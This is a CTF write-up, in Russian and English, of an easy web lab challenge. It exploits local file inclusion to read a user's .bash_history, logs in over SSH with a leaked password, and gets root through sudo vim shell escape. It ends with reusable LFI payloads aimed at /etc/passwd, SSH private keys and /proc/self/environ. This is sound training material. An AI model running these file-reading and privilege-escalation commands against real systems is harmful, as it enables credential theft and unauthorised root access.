# AUESCity Police — Port 8004

**Platform:** NatCTF | **Category:** Web | **Difficulty:** Easy | **Date:** 2026-05-12 | **Status:** ✅

---

## Target
- **Host:** 192.168.101.25:8004
- **Стек:** Apache 2.4 / PHP

---

## Суть

> Портал полиции с LFI в странице отчётов. Через `?file=` читаем `.bash_history` пользователя `policeuser` — там MySQL-команда с паролем. SSH как `policeuser`, затем `sudo vim` через GTFOBins для root.

---

## Разведка

### Что нашли
- Apache, путь: `/var/www/html/police/`
- `robots.txt` ссылается на `/police/reports.php`
- `reports.php` принимает параметр `?file=` и читает содержимое
- Слабая фильтрация: только `.php` расширение блокировано
- `/home/policeuser/.bash_history` содержит пароль

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/robots.txt` | GET | Hint на reports.php |
| `/police/reports.php?file=` | GET | LFI — читает локальные файлы |
| `/police/search.php` | POST | OS Command Injection (bonus) |

---

## Эксплуатация

### Шаги

**1. Читаем robots.txt**

```bash
curl http://192.168.101.25:8004/robots.txt
# Находим: /police/reports.php
```

**2. LFI → .bash_history**

```bash
curl 'http://192.168.101.25:8004/police/reports.php?file=/home/policeuser/.bash_history'
```

Результат из bash_history:
```
mysql -u policeuser -p[redacted] police_db
sudo vim /var/log/police_access.log
```

**3. SSH как policeuser**

```bash
ssh policeuser@192.168.101.25
# Пароль: [redacted]
```

**4. User flag**

```bash
find /home/policeuser -name '.*' 2>/dev/null
cat /home/policeuser/evidence/2025/.case_secret
# или
cat /home/policeuser/user.txt
```

**5. Escalation via sudo vim (GTFOBins)**

```bash
sudo -l
# policeuser ALL=(root) NOPASSWD: /usr/bin/vim /var/log/police_access.log

sudo /usr/bin/vim /var/log/police_access.log
```

В vim нажимаем ESC, затем:
```vim
:set shell=/bin/sh
:shell
```

Теперь мы root:
```bash
cat /root/police_root.txt
```

### Итоговый пейлоад
```bash
# LFI
curl 'http://192.168.101.25:8004/police/reports.php?file=/home/policeuser/.bash_history'

# GTFOBins vim
sudo /usr/bin/vim /var/log/police_access.log
# :set shell=/bin/sh
# :shell
```

---

## Лут

| Что | Значение |
|-----|----------|
| policeuser creds | `policeuser:[redacted]` |
| 🚩 Flag 1 (user) | `natctf{REDACTED}` |
| 🚩 Flag 2 (root) | `natctf{REDACTED}` |

---

## Вывод

> LFI без блокировки абсолютных путей = чтение любых файлов. `.bash_history` — классика: люди вводят пароли прямо в командах. vim через sudo — стандартный GTFOBins: `:set shell=` даёт шелл.

---

## Пейлоады на будущее

```bash
# LFI — типичные цели
curl 'http://host/page.php?file=/etc/passwd'
curl 'http://host/page.php?file=/home/<user>/.bash_history'
curl 'http://host/page.php?file=/home/<user>/.ssh/id_rsa'
curl 'http://host/page.php?file=/proc/self/environ'

# GTFOBins — vim shell
sudo vim /any/file
# :set shell=/bin/sh
# :shell
```

---

## References
- `/home/policeuser/evidence/2025/.case_secret` — Flag 1
- `/root/police_root.txt` — Flag 2
- GTFOBins vim: https://gtfobins.github.io/gtfobins/vim/
